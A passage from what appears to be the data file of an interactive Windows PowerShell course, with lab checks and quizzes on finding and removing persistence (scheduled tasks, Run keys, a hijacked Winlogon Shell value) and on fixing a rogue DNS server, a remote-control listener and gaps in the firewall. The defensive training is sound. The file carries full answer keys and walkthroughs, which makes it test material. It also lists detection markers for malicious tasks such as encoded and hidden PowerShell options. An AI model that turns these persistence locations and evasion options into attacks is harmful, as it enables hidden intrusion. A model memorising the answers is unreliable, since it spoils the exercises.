it start here?"},{id:"fix",title:"Set `Shell` back to what it should be",type:"simulated_state",condition:"reg(HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon, Shell, explorer.exe)",see:{t:"Where programs hide",id:"s-where-programs-hide"},near:[{k:"cmd",re:"remove-itemproperty.*shell",fl:"i",html:"Without this value, no desktop would start. Set it: <code>Set-ItemProperty ... Shell explorer.exe</code>."}],hints:["<code>Set-ItemProperty</code>: path, name, new data.","The new data is <code>explorer.exe</code>.","<code>Set-ItemProperty &#39;HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon&#39; Shell explorer.exe</code>"],learnHtml:"Be careful here: with a wrong value, the next person who signs in sees an empty screen. The right value is one word.",answer:{cmds:["Set-ItemProperty 'HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon' Shell explorer.exe"]},titleHtml:"Set <code>Shell</code> back to what it should be"},{id:"base",title:"Save a list of all tasks as `C:\\Reports\\tasks.csv`, to compare it next month",type:"simulated_state",condition:"wLike(C:\\Reports\\tasks.csv, /Morning report/i)",see:{t:"Clean up",id:"s-clean-up"},near:[{k:"cmd",re:"export-csv (?!.*reports)",fl:"i",html:"Put it into the folder Reports: <code>C:\\Reports\\tasks.csv</code>."}],hints:["Choose some columns, then <code>Export-Csv</code>.","<code>Get-ScheduledTask | Select-Object TaskPath, TaskName, State, Author | Export-Csv C:\\Reports\\tasks.csv -NoTypeInformation</code>"],learnHtml:"Now the computer is clean. This is the best moment for a <strong>baseline</strong>: a list of what is normal. Next month, <code>Compare-Object</code> shows you in seconds what is new.",answer:{cmds:["Get-ScheduledTask | Select-Object TaskPath, TaskName, State, Author | Export-Csv C:\\Reports\\tasks.csv -NoTypeInformation"]},titleHtml:"Save a list of all tasks as <code>C:\\Reports\\tasks.csv</code>, to compare it next month"}],flags:[],quiz:[{id:"q1",prompt:"What does persistence mean in security?",options:["A strong password","Ways for an attacker to come back after a restart","A long uptime","A backup"],correct:1,explanation:"Tasks, services, Run keys and startup folders are the common ones. Clean all of them, or the attacker is back tomorrow.",promptHtml:"What does persistence mean in security?",optionsHtml:["A strong password","Ways for an attacker to come back after a restart","A long uptime","A backup"],explHtml:"Tasks, services, Run keys and startup folders are the common ones. Clean all of them, or the attacker is back tomorrow."},{id:"q2",prompt:"Is Base64 encryption?",options:["Yes, a strong one","No, anybody can turn it back without a key","Only in PowerShell","Yes, but an old one"],correct:1,explanation:"It only makes the text unreadable for people in a hurry. Encoded commands are suspicious because honest scripts rarely need them.",promptHtml:"Is Base64 encryption?",optionsHtml:["Yes, a strong one","No, anybody can turn it back without a key","Only in PowerShell","Yes, but an old one"],explHtml:"It only makes the text unreadable for people in a hurry. Encoded commands are suspicious because honest scripts rarely need them."},{id:"q3",prompt:"Why disable a malicious task before you delete it?",options:["You keep the evidence: its author, time, command and account","Deleting takes too long","It is more polite","Windows forbids deleting"],correct:0,explanation:"First stop it, then save what it tells you, then remove it.",promptHtml:"Why disable a malicious task before you delete it?",optionsHtml:["You keep the evidence: its author, time, command and account","Deleting takes too long","It is more polite","Windows forbids deleting"],explHtml:"First stop it, then save what it tells you, then remove it."},{id:"q4",prompt:"What should the value `Shell` under Winlogon contain?",options:["`explorer.exe`","`cmd.exe`","`powershell.exe`","Nothing"],correct:0,explanation:"Everything behind it, separated by a comma, starts together with the desktop. Two programs there are an alarm.",promptHtml:"What should the value <code>Shell</code> under Winlogon contain?",optionsHtml:["<code>explorer.exe</code>","<code>cmd.exe</code>","<code>powershell.exe</code>","Nothing"],explHtml:"Everything behind it, separated by a comma, starts together with the desktop. Two programs there are an alarm."},{id:"q5",prompt:"You removed the malicious task, and the next day it is there again. What is the best explanation?",options:["Windows restores tasks","There is another hiding place that puts it back","The clock is wrong","The task was not malicious"],correct:1,explanation:"Attackers use several ways that repair each other. Look at all places first, then clean them in one go.",promptHtml:"You removed the malicious task, and the next day it is there again. What is the best explanation?",optionsHtml:["Windows restores tasks","There is another hiding place that puts it back","The clock is wrong","The task was not malicious"],explHtml:"Attackers use several ways that repair each other. Look at all places first, then clean them in one go."}],groups:[{title:"Work while you sleep",checks:["make","run","res"]},{title:"The task that does not belong",checks:["odd","as","dec","off"]},{title:"Other hiding places",checks:["folder","runk","clean","shell","fix","base"]}],walk:`<ol>
<li>The three lines above, with <code>Register-ScheduledTask &quot;Morning report&quot;</code></li>
<li><code>Start-ScheduledTask &quot;Morning report&quot;</code>, <code>Get-Content C:\\Reports\\today.txt</code></li>
<li><code>Get-ScheduledTaskInfo &quot;Morning report&quot;</code>: LastTaskResult 0</li>
<li><code>Get-ScheduledTask | Select-Object TaskPath, TaskName, Author</code>: Display Driver Check</li>
<li><code>(Get-ScheduledTask &quot;Display Driver Check&quot;).Principal</code>: SYSTEM</li>
<li><code>(Get-ScheduledTask &quot;Display Driver Check&quot;).Actions.Arguments</code>, then decode: 203.0.113.80</li>
<li><code>Disable-ScheduledTask &quot;Display Driver Check&quot;</code></li>
<li><code>Get-ChildItem</code> in the Startup folder: welcome.vbs</li>
<li><code>Get-ItemProperty HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run</code>: AudioHelper</li>
<li><code>Remove-Item</code> for the file, <code>Remove-ItemProperty</code> for the value</li>
<li><code>(Get-ItemProperty &#39;HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon&#39;).Shell</code>: C:\\ProgramData\\w.exe</li>
<li><code>Set-ItemProperty</code> with <code>Shell explorer.exe</code></li>
<li><code>Get-ScheduledTask | Select-Object TaskPath, TaskName, State, Author | Export-Csv C:\\Reports\\tasks.csv -NoTypeInformation</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to let Windows do something at a given time</li>
<li>Where programs hide so that they start by themselves</li>
<li>How to read a hidden command</li>
<li>How to clean up without destroying evidence</li>
</ul>
<h2 id="s-a-task-has-parts">A task has parts</h2>
<p>A <strong>scheduled task</strong> runs a program at a time or after an event. It is the cron of Windows.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Part</th>
<th>Says</th>
<th>Command</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Action</strong></td>
<td>What to run</td>
<td><code>New-ScheduledTaskAction -Execute powershell.exe -Argument &quot;-File C:\\Scripts\\report.ps1&quot;</code></td>
</tr>
<tr>
<td><strong>Trigger</strong></td>
<td>When</td>
<td><code>New-ScheduledTaskTrigger -Daily -At 7:30am</code></td>
</tr>
<tr>
<td><strong>Principal</strong></td>
<td>As whom</td>
<td><code>New-ScheduledTaskPrincipal -UserId SYSTEM -RunLevel Highest</code></td>
</tr>
</tbody></table></div>
<p>Then put it together:</p>
<pre><code>$a = New-ScheduledTaskAction -Execute powershell.exe -Argument &quot;-File C:\\Scripts\\report.ps1&quot;
$t = New-ScheduledTaskTrigger -Daily -At 7:30am
Register-ScheduledTask &quot;Morning report&quot; -Action $a -Trigger $t
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Trigger</th>
<th>Runs</th>
</tr>
</thead>
<tbody><tr>
<td><code>-Once -At ...</code></td>
<td>One time</td>
</tr>
<tr>
<td><code>-Daily -At 6pm</code></td>
<td>Every day</td>
</tr>
<tr>
<td><code>-Weekly -DaysOfWeek Monday -At 9am</code></td>
<td>Every Monday</td>
</tr>
<tr>
<td><code>-AtLogOn</code></td>
<td>When somebody signs in</td>
</tr>
<tr>
<td><code>-AtStartup</code></td>
<td>When the computer starts</td>
</tr>
</tbody></table></div>
<p>The classic program does it in one line:</p>
<pre><code>schtasks /create /tn &quot;Morning report&quot; /tr &quot;powershell -File C:\\Scripts\\report.ps1&quot; /sc daily /st 07:30
</code></pre>
<h2 id="s-look-after-them">Look after them</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>Get-ScheduledTask</code></td>
<td>Lists all</td>
</tr>
<tr>
<td><code>Get-ScheduledTaskInfo name</code></td>
<td>Last run, last result, next run</td>
</tr>
<tr>
<td><code>(Get-ScheduledTask name).Actions</code></td>
<td>What does it run?</td>
</tr>
<tr>
<td><code>Start-ScheduledTask name</code></td>
<td>Runs it now</td>
</tr>
<tr>
<td><code>Disable-ScheduledTask name</code></td>
<td>Keeps it, but it does not run</td>
</tr>
<tr>
<td><code>Unregister-ScheduledTask name</code></td>
<td>Deletes it</td>
</tr>
</tbody></table></div>
<div class="md-t"><table>
<thead>
<tr>
<th>Last result</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td>0</td>
<td>It worked</td>
</tr>
<tr>
<td>1</td>
<td>The program reported an error</td>
</tr>
<tr>
<td>2</td>
<td>A file was not found</td>
</tr>
<tr>
<td>267011</td>
<td>It has not run yet</td>
</tr>
<tr>
<td>267009</td>
<td>It is running right now</td>
</tr>
</tbody></table></div>
<h2 id="s-where-programs-hide">Where programs hide</h2>
<p>Attackers want to come back after a restart. This is called <strong>persistence</strong>. Look at these places:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Place</th>
<th>Who can write there?</th>
</tr>
</thead>
<tbody><tr>
<td>Scheduled tasks</td>
<td>Everybody for themselves, administrators for SYSTEM</td>
</tr>
<tr>
<td>Services</td>
<td>Administrators</td>
</tr>
<tr>
<td><code>HKCU\\...\\Run</code>, <code>RunOnce</code></td>
<td>The person who is signed in</td>
</tr>
<tr>
<td><code>HKLM\\...\\Run</code>, <code>RunOnce</code></td>
<td>Administrators</td>
</tr>
<tr>
<td>Startup folder of a person: <code>AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup</code></td>
<td>This person</td>
</tr>
<tr>
<td>Startup folder for all: <code>C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\Startup</code></td>
<td>Administrators</td>
</tr>
<tr>
<td><code>HKLM\\...\\Windows NT\\CurrentVersion\\Winlogon</code>, values <code>Shell</code> and <code>Userinit</code></td>
<td>Administrators</td>
</tr>
<tr>
<td>WMI event subscriptions</td>
<td>Administrators</td>
</tr>
</tbody></table></div>
<p>A quick look at the common ones:</p>
<pre><code>Get-CimInstance Win32_StartupCommand | Format-List Name, Command, Location, User
</code></pre>
<p>On a real computer, the free tool <strong>Autoruns</strong> from Microsoft&#39;s Sysinternals shows nearly all of them, and marks programs without a signature.</p>
<p><code>Shell</code> must be <code>explorer.exe</code> and nothing else. <code>Userinit</code> must be <code>C:\\Windows\\system32\\userinit.exe,</code> with the comma at the end.</p>
<h2 id="s-what-makes-a-task-suspicious">What makes a task suspicious?</h2>
<ul>
<li>It is in the folder of Microsoft, but the <strong>author</strong> is somebody else</li>
<li>No description</li>
<li>It runs PowerShell, <code>cmd</code>, <code>wscript</code>, <code>mshta</code> or <code>rundll32</code></li>
<li>The program lives in <code>AppData</code>, <code>Temp</code>, <code>ProgramData</code> or <code>Users\\Public</code></li>
<li>Options such as <code>-w hidden</code>, <code>-enc</code>, <code>-ep bypass</code></li>
<li>It runs every few minutes, as SYSTEM</li>
</ul>
<h2 id="s-hidden-commands">Hidden commands</h2>
<p>PowerShell accepts a command in <strong>Base64</strong>, with <code>-EncodedCommand</code>, or <code>-enc</code> for short. Base64 is only another way of writing. There is no key, and everybody can turn it back:</p>
<pre><code>$a = &quot;IwAgAGwAYQBiAA==&quot;
[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($a))
</code></pre>
<p>PowerShell uses Unicode with two bytes for each character. That is why the encoded text has so many <code>A</code> letters in it.</p>
<p>Never run it to find out what it does. Decode it and read.</p>
<h2 id="s-clean-up">Clean up</h2>
<ol>
<li><strong>Look at everything first.</strong> Several hiding places often repair each other.</li>
<li><strong>Save the evidence</strong>: <code>Export-ScheduledTask</code>, <code>reg export</code>, hashes, times.</li>
<li><strong>Disable, then delete.</strong> All of them in one go.</li>
<li><strong>Restart and look again.</strong></li>
<li>Compare with a list from a clean day, a <strong>baseline</strong>.</li>
</ol>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://learn.microsoft.com/en-us/powershell/module/scheduledtasks/register-scheduledtask" target="_blank" rel="noopener noreferrer">Register-ScheduledTask</a></li>
<li><a href="https://learn.microsoft.com/en-us/sysinternals/downloads/autoruns" target="_blank" rel="noopener noreferrer">Autoruns</a></li>
<li><a href="https://attack.mitre.org/tactics/TA0003/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK: Persistence</a></li>
</ul>
`,module:"04-windows-101",rabbits:[{id:"chernobyl",title:"The virus with a calendar",story:"The virus CIH slept in programs and waited for 26 April, the day of the accident in Chernobyl. In 1999 it woke up in many thousands of computers and wrote over the chip that starts the machine. Those computers never started again.",clue:"Make a trigger for 26 April, the date for which a famous virus waited.",when:"tried(/(04-26|4\\/26|26 ?apr|apr\\w* 26)/i)",link:["The CIH virus","https://en.wikipedia.org/wiki/CIH_(computer_virus)"],clueHtml:"Make a trigger for 26 April, the date for which a famous virus waited."},{id:"base64joke",title:"A message for those who decode",story:"You decoded a text just because it looked encoded. Welcome to the club. People hide jokes in Base64 on websites, in job offers and on birthday cakes. One company looked for engineers with a line that only curious people would read.",clue:"Decode this in PowerShell: SABlAGwAbABvACwAIABjAHUAcgBpAG8AdQBzACAAcABlAHIAcwBvAG4A",when:"tried(/SABlAGwAbABvACwAIABjAHUAcgBpAG8AdQBz/)",link:["Base64","https://en.wikipedia.org/wiki/Base64"],clueHtml:"Decode this in PowerShell: SABlAGwAbABvACwAIABjAHUAcgBpAG8AdQBzACAAcABlAHIAcwBvAG4A"},{id:"groundhog",title:"Every day at six",story:"In the film Groundhog Day, a man wakes up at 6:00 to the same song on the same day, again and again. Fans have counted how long he was stuck. The director once said ten years, later more like thirty or forty.",clue:"Make a trigger for every day at six in the morning. Every. Day.",when:`tried(/-daily -at ['\\"]?(0?6 ?am|0?6:00( ?am)?)['\\"]?(\\s|$|\\))/i) || tried(/daily.*\\/st 06:00/i)`,link:["How long was he there?","https://en.wikipedia.org/wiki/Groundhog_Day_(film)"],clueHtml:"Make a trigger for every day at six in the morning. Every. Day."}]},{schema_version:1,id:"11-network",title:"Network and firewall",summary:"The web does not work, a program is listening that nobody ordered, and the firewall has a hole. Repair all three.",track:"core",difficulty:"intermediate",estimated_minutes:50,tags:["windows","network","dns","firewall","ports"],objectives:["Read and test the network settings","Repair a wrong DNS server","Match open ports to programs","Write and check firewall rules"],standards:{mitre_attack:["T1557","T1219","T1562.004","T1049","T1016"],nist:["SP 800-41"]},lesson:"lesson.md",desktop:{machine:"win",term:"powershell",apps:["powershell","psadmin","winsec","taskmgr","guide"],open:["powershell"],gooddns:"10.20.4.2",net:{ifs:[{dns:["203.0.113.53"]}],conns:[{lport:4899,pid:5320},{laddr:"10.20.4.112",lport:4899,raddr:"198.51.100.7",rport:52114,state:"Established",pid:5320}],hosts:{"198.51.100.7":{name:"unknown",ports:[],far:!0}}},files:[{path:"C:\\ProgramData\\RSupport\\rsupport.exe",exe:77,strings:["SHELLSCHOOL lab sample, harmless"],age:6}],procs:[{pid:5320,ppid:3020,name:"rsupport.exe",path:"C:\\ProgramData\\RSupport\\rsupport.exe",cmd:"C:\\ProgramData\\RSupport\\rsupport.exe --listen 4899",rss:18200,since:"3h"}],fwrules:[{disp:"Remote Support (TCP-In)",dir:"Inbound",act:"Allow",proto:"TCP",lport:"4899",prog:"C:\\ProgramData\\RSupport\\rsupport.exe"}],fwprofiles:{Public:!1},sites:{"http://web01/berths":'{ "updated": "2026-11-18 09:00", "berths": [ { "no": 1, "ship": "MV Halcyon" }, { "no": 2, "ship": null }, { "no": 3, "ship": "MV Northwind" }, { "no": 4, "ship": "closed" } ] }',"http://web01":"<html><title>Harbourline intranet</title></html>"}},checks:[{id:"ip",title:"Which IP address does this laptop have?",type:"answer_submitted",prompt:"IP address",accept:["10.20.4.112","10.20.4.112/24"],see:{t:"The settings",id:"s-the-settings"},near:[{k:"ans",v:"10.20.4.1",html:"That is the default gateway, the router. The address of this laptop is two lines higher."},{k:"ans",v:"255.255.255.0",html:"That is the subnet mask. Look one line higher."}],hints:["Type <code>ipconfig</code>, and look at the adapter called Ethernet.","The line is called IPv4 Address.","It is <strong>10.20.4.112</strong>."],learnHtml:"Every search for a network fault starts at the same place: does this computer have an <strong>IP address</strong>? <code>ipconfig</code> has answered this question for thirty years.",answer:{v:"10.20.4.112"},titleHtml:"Which IP address does this laptop have?"},{id:"gw",title:"Is the way out open? Ping the default gateway",type:"simulated_state",condition:"ping == 10.20.4.1",see:{t:"Find the fault",id:"s-find-the-fault"},near:[{k:"cmd",re:"^ping gateway",fl:"i",html:"Use its address, from the last line of <code>ipconfig</code>."}],hints:["The address of the gateway stands in the output of <code>ipconfig</code>.","Type <code>ping 10.20.4.1</code>."],learnHtml:"The <strong>default gateway</strong> is the router, the door to everything outside of this network. If it answers, cable and local network are fine. <code>ping</code> sends a small packet and waits for the echo.",answer:{cmds:["ping 10.20.4.1"]},titleHtml:"Is the way out open? Ping the default gateway"},{id:"name",title:"Ping `web01` by its name, then by its address `10.20.4.20`. What is the difference?",type:"simulated_state",condition:"dns-failed == web01 && typed(/(ping|test-connection|test-netconnection|tnc).*10\\.20\\.4\\.20\\b/i)",see:{t:"Find the fault",id:"s-find-the-fault"},near:[{k:"if",cond:"dns-failed == web01",html:"The name does not work. And the address? <code>ping 10.20.4.20</code>"}],hints:["Two commands: <code>ping web01</code>, then <code>ping 10.20.4.20</code>.","The name fails, the address works. So the way is fine, and nobody can translate the name."],learnHtml:"Now a server of the company. First by its name, then by its address. If only one of the two works, you know a lot about the fault.",answer:{cmds:["ping web01","ping 10.20.4.20"]},titleHtml:"Ping <code>web01</code> by its name, then by its address <code>10.20.4.20</code>. What is the difference?"},{id:"dns",title:"So names are the problem. Which DNS server is this laptop using?",type:"answer_submitted",prompt:"IP address",accept:["203.0.113.53"],see:{t:"DNS",id:"s-dns"},near:[{k:"ans",v:"10.20.4.2",html:"That would be the right one. Which one is set now?"},{k:"ans",v:"10.20.4.1",html:"That is the gateway. Look at the DNS server: <code>Get-DnsClientServerAddress</code>."}],hints:["<code>Get-DnsClientServerAddress</code> shows it, and <code>ipconfig /all</code> as well.","Look at the adapter Ethernet, the column ServerAddresses.","It is <strong>203.0.113.53</strong>, an address from outside. Our own server is 10.20.4.2."],learnHtml:"Names are translated by a <strong>DNS server</strong>. If it is wrong or dead, &quot;the internet is broken&quot;, although everything else works. Look at which server this laptop asks.",answer:{v:"203.0.113.53"},titleHtml:"So names are the problem. Which DNS server is this laptop using?"},{id:"fix",title:"This server is not ours. Set the right one: `10.20.4.2`",type:"simulated_state",condition:"dnsis(10.20.4.2)",see:{t:"DNS",id:"s-dns"},near:[{k:"if",cond:"pserror ~ /System Error 5/",html:"Access is denied: this needs the window PowerShell (Admin)."}],hints:["The command is <code>Set-DnsClientServerAddress</code>. It needs the adapter and the new address.","In the administrator window: <code>Set-DnsClientServerAddress -InterfaceAlias Ethernet -ServerAddresses 10.20.4.2</code>"],learnHtml:"Somebody has changed this setting. With a DNS server of their own, attackers can send people to false websites, although the address looks right. Changing it back needs administrator rights.",answer:{cmds:["[psadmin] Set-DnsClientServerAddress -InterfaceAlias Ethernet -ServerAddresses 10.20.4.2"]},titleHtml:"This server is not ours. Set the right one: <code>10.20.4.2</code>"},{id:"res",title:"Empty the DNS cache, and look up `web01`",type:"simulated_state",condition:"flushdns && dns == web01 || flushdns && typed(/nslookup web01/i) && dnsis(10.20.4.2)",see:{t:"DNS",id:"s-dns"},near:[{k:"if",cond:"flushdns",html:"Empty. Now ask for the name: <code>Resolve-DnsName web01</code>."}],hints:["The classic command is <code>ipconfig</code> with an option that sounds like a bathroom.","<code>ipconfig /flushdns</code>, then <code>Resolve-DnsName web01</code>."],learnHtml:"Windows remembers old answers for a while, also the wrong ones. This memory is called the <strong>cache</strong>. Empty it, then ask again.",answer:{cmds:["ipconfig /flushdns","Resolve-DnsName web01"]},titleHtml:"Empty the DNS cache, and look up <code>web01</code>"},{id:"web",title:"Fetch `http://web01/berths`. Which berth is free?",type:"answer_submitted",prompt:"Number",accept:["2","berth 2"],see:{t:"Fetch from the web",id:"s-fetch-from-the-web"},near:[{k:"ans",v:"4",html:"That one is closed. Which one has no ship at all?"},{k:"cmd",re:"^curl http",fl:"i",html:"In PowerShell 5.1, <code>curl</code> means Invoke-WebRequest. For data, <code>Invoke-RestMethod</code> is better."}],hints:["<code>Invoke-RestMethod http://web01/berths</code> shows an object with a list in it.","<code>(Invoke-RestMethod http://web01/berths).berths</code> shows the list. Which one has no ship?","Berth <strong>2</strong> is free."],learnHtml:"Now the intranet works again. A web service gives its data as JSON. <code>Invoke-RestMethod</code> fetches it and makes objects of it, so you can use dots as always.",answer:{v:"2"},titleHtml:"Fetch <code>http://web01/berths</code>. Which berth is free?"},{id:"port",title:"Can this laptop reach file sharing on `files01`? Test port 445",type:"simulated_state",condition:"typed(/(test-netconnection|tnc)(?=.*files01)(?=.*(445|smb))/i)",see:{t:"Find the fault",id:"s-find-the-fault"},near:[{k:"cmd",re:"^ping .*445",fl:"i",html:"Ping knows no ports. Use <code>Test-NetConnection files01 -Port 445</code>."}],hints:["It needs a name and <code>-Port</code>.","<code>Test-NetConnection files01 -Port 445</code>. Look at TcpTestSucceeded."],learnHtml:"Ping only says that a computer is there. <strong>Test-NetConnection</strong> knocks at one port, so you learn whether the service behind it can be reached. 445 is file sharing.",answer:{cmds:["Test-NetConnection files01 -Port 445"]},titleHtml:"Can this laptop reach file sharing on <code>files01</code>? Test port 445"},{id:"lis",title:"One listening port does not belong to Windows. Which one?",type:"answer_submitted",prompt:"Port",accept:["4899"],see:{t:"Ports and programs",id:"s-ports-and-programs"},near:[{k:"ans",v:"445",html:"That is file sharing, it belongs to Windows. Look for one between 1000 and 49000."},{k:"ans",v:"49664",html:"From 49664 on, these are RPC services of Windows. Look for one between 1000 and 49000."}],hints:["<code>Get-NetTCPConnection -State Listen</code> shows all of them.","Cross out the ports of Windows. The table is in the lesson.","Port <strong>4899</strong> is left."],learnHtml:"Behind each <strong>listening port</strong>, a program waits for visitors. Windows itself uses 135, 139, 445, and some above 49664. Everything else needs an explanation.",answer:{v:"4899"},titleHtml:"One listening port does not belong to Windows. Which one?"},{id:"prog",title:"Which program is behind it?",type:"answer_submitted",prompt:"Name",accept:["rsupport","rsupport.exe"],see:{t:"Ports and programs",id:"s-ports-and-programs"},near:[{k:"ans",v:"5320",html:"That is the number. What is the name? <code>Get-Process -Id 5320</code>"}],hints:["The number is 5320. Ask <code>Get-Process</code>.","<code>Get-Process -Id 5320 | Select-Object Name, Path</code>","It is <strong>rsupport</strong>, in C:\\ProgramData. A tool for remote control."],learnHtml:"The last column, OwningProcess, is the number of the process. With it, you find the program, its folder and its command line.",answer:{v:"rsupport"},titleHtml:"Which program is behind it?"},{id:"far",title:"Somebody is connected to it right now. From which address?",type:"answer_submitted",prompt:"IP address",accept:["198.51.100.7"],see:{t:"Ports and programs",id:"s-ports-and-programs"},near:[{k:"ans",v:"10.20.4.17",html:"That is the file server. Look at the line with local port 4899."}],hints:["<code>Get-NetTCPConnection -State Established</code>, and look for local port 4899.","The other side stands under RemoteAddress.","It is <strong>198.51.100.7</strong>, an address on the internet."],learnHtml:"The state <strong>Established</strong> means that a connection is running right now. So somebody may be watching this screen at this moment.",answer:{v:"198.51.100.7"},titleHtml:"Somebody is connected to it right now. From which address?"},{id:"end",title:"End this program, and switch off the firewall rule that lets it in",detail:"The rule is called `Remote Support (TCP-In)`.",type:"simulated_state",condition:"noproc(rsupport.exe) && nofwrule(Remote Support (TCP-In))",see:{t:"Rules",id:"s-rules"},near:[{k:"if",cond:"noproc(rsupport.exe)",html:"The program is gone, but the door is still open. Disable the rule in the administrator window."},{k:"if",cond:"nofwrule(Remote Support (TCP-In))",html:"The door is closed, but the program is still running, and its connection as well. End it."}],hints:["<code>Stop-Process -Name rsupport</code>, then <code>Disable-NetFirewallRule</code> with <code>-DisplayName</code>.","The name of the rule has spaces and brackets, so put it in quotes.","<code>Stop-Process -Name rsupport</code>, then in the administrator window <code>Disable-NetFirewallRule -DisplayName &quot;Remote Support (TCP-In)&quot;</code>"],learnHtml:"End the program first, then close the door. If you only end it, it could be started again, and the firewall would still let visitors in. The rule needs the administrator window.",answer:{cmds:["Stop-Process -Name rsupport",'[psadmin] Disable-NetFirewallRule -DisplayName "Remote Support (TCP-In)"']},titleHtml:"End this program, and switch off the firewall rule that lets it in",detailHtml:"The rule is called <code>Remote Support (TCP-In)</code>."},{id:"rule",title:"Nobody here may use Telnet. Block TCP port 23 for outgoing connections",type:"simulated_state",condition:"fwrule(dir=Outbound, act=Block, rport=23, proto=TCP, on=true)",see:{t:"Rules",id:"s-rules"},near:[{k:"cmd",re:"new-netfirewallrule(?=.*outbound)(?=.*-localport)",fl:"i",html:"For outgoing traffic, the port of the other side counts. Use <code>-RemotePort 23</code>."},{k:"cmd",re:"new-netfirewallrule(?!.*-direction)",fl:"i",html:"Without a direction it becomes a rule for incoming traffic. Add <code>-Direction Outbound</code>."},{k:"cmd",re:"new-netfirewallrule(?!.*-action)",fl:"i",html:"Without an action it allows. Add <code>-Action Block</code>."}],hints:["A new rule needs a name, a direction, a protocol, a port and an action.","<code>-Direction Outbound -Protocol TCP -RemotePort 23 -Action Block</code>","<code>New-NetFirewallRule -DisplayName &quot;Block Telnet&quot; -Direction Outbound -Protocol TCP -RemotePort 23 -Action Block</code>"],learnHtml:"<strong>Telnet</strong> sends everything without encryption, also passwords. A rule for outgoing traffic makes sure that nobody uses it from here. For something that goes out, the port of the other side counts: RemotePort.",answer:{cmds:['[psadmin] New-NetFirewallRule -DisplayName "Block Telnet" -Direction Outbound -Protocol TCP -RemotePort 23 -Action Block']},titleHtml:"Nobody here may use Telnet. Block TCP port 23 for outgoing connections"},{id:"pub",title:"For one kind of network, the firewall is off. Switch it on",type:"simulated_state",condition:"fwon()",see:{t:"The firewall",id:"s-the-firewall"},near:[{k:"cmd",re:"-enabled \\$true",fl:"i",html:"This parameter wants the word: <code>-Enabled True</code>."}],hints:["<code>Get-NetFirewallProfile | Select-Object Name, Enabled</code> shows them.","<code>Set-NetFirewallProfile -Profile Public -Enabled True</code>, or the switch in Windows Security."],learnHtml:"The firewall has three <strong>profiles</strong>. Public is for networks where you trust nobody: hotels, trains, airports. It is the one that matters most for a laptop, and it is off.",answer:{cmds:["[psadmin] Set-NetFirewallProfile -Profile Public -Enabled True"]},titleHtml:"For one kind of network, the firewall is off. Switch it on"}],flags:[],quiz:[{id:"q1",prompt:"Ping by address works, ping by name does not. Where is the fault?",options:["The cable","The other computer","The firewall","DNS"],correct:3,explanation:"The way is fine, only the translation of the name fails. The famous sentence: it is always DNS.",promptHtml:"Ping by address works, ping by name does not. Where is the fault?",optionsHtml:["The cable","The other computer","The firewall","DNS"],explHtml:"The way is fine, only the translation of the name fails. The famous sentence: it is always DNS."},{id:"q2",prompt:"Why is a strange DNS server dangerous?",options:["It uses too much power","It is slow","It can send you to other computers, with the right name in the address bar","It costs money"],correct:2,explanation:"Whoever answers your DNS questions decides where your connections go.",promptHtml:"Why is a strange DNS server dangerous?",optionsHtml:["It uses too much power","It is slow","It can send you to other computers, with the right name in the address bar","It costs money"],explHtml:"Whoever answers your DNS questions decides where your connections go."},{id:"q3",prompt:"What does the state `Listen` mean?",options:["Somebody is spying","The connection has ended","The port is blocked","A program waits for connections on this port"],correct:3,explanation:"`Established` is a running connection. Every listening port is a door, so you should know which program stands behind it.",promptHtml:"What does the state <code>Listen</code> mean?",optionsHtml:["Somebody is spying","The connection has ended","The port is blocked","A program waits for connections on this port"],explHtml:"<code>Established</code> is a running connection. Every listening port is a door, so you should know which program stands behind it."},{id:"q4",prompt:"What does the Windows firewall do by default?",options:["It only counts","It allows everything","It blocks incoming connections and allows outgoing ones","It blocks everything"],correct:2,explanation:"Programs add rules for what may come in. Outgoing traffic is free unless a rule blocks it.",promptHtml:"What does the Windows firewall do by default?",optionsHtml:["It only counts","It allows everything","It blocks incoming connections and allows outgoing ones","It blocks everything"],explHtml:"Programs add rules for what may come in. Outgoing traffic is free unless a rule blocks it."},{id:"q5",prompt:"Which profile is right for the Wi-Fi of a hotel?",options:["Public","Private","Domain","None"],correct:0,explanation:"Public is the strictest one. Nobody in the hotel needs to see your computer.",promptHtml:"Which profile is right for the Wi-Fi of a hotel?",optionsHtml:["Public","Private","Domain","None"],explHtml:"Public is the strictest one. Nobody in the hotel needs to see your computer."}],groups:[{title:"From the inside to the outside",checks:["ip","gw","name","dns"]},{title:"Repair DNS",checks:["fix","res","web","port"]},{title:"The uninvited guest",checks:["lis","prog","far","end"]},{title:"Close the gaps",checks:["rule","pub"]}],walk:`<ol>
<li><code>ipconfig</code>: 10.20.4.112</li>
<li><code>ping 10.20.4.1</code></li>
<li><code>ping web01</code> fails, <code>ping 10.20.4.20</code> works</li>
<li><code>Get-DnsClientServerAddress</code>: 203.0.113.53</li>
<li>Administrator: <code>Set-DnsClientServerAddress -InterfaceAlias Ethernet -ServerAddresses 10.20.4.2</code></li>
<li><code>ipconfig /flushdns</code>, <code>Resolve-DnsName web01</code></li>
<li><code>(Invoke-RestMethod http://web01/berths).berths</code>: 2</li>
<li><code>Test-NetConnection files01 -Port 445</code></li>
<li><code>Get-NetTCPConnection -State Listen</code>: 4899</li>
<li><code>Get-Process -Id 5320</code>: rsupport</li>
<li><code>Get-NetTCPConnection -State Established</code>: 198.51.100.7</li>
<li><code>Stop-Process -Name rsupport</code>, administrator: <code>Disable-NetFirewallRule -DisplayName &quot;Remote Support (TCP-In)&quot;</code></li>
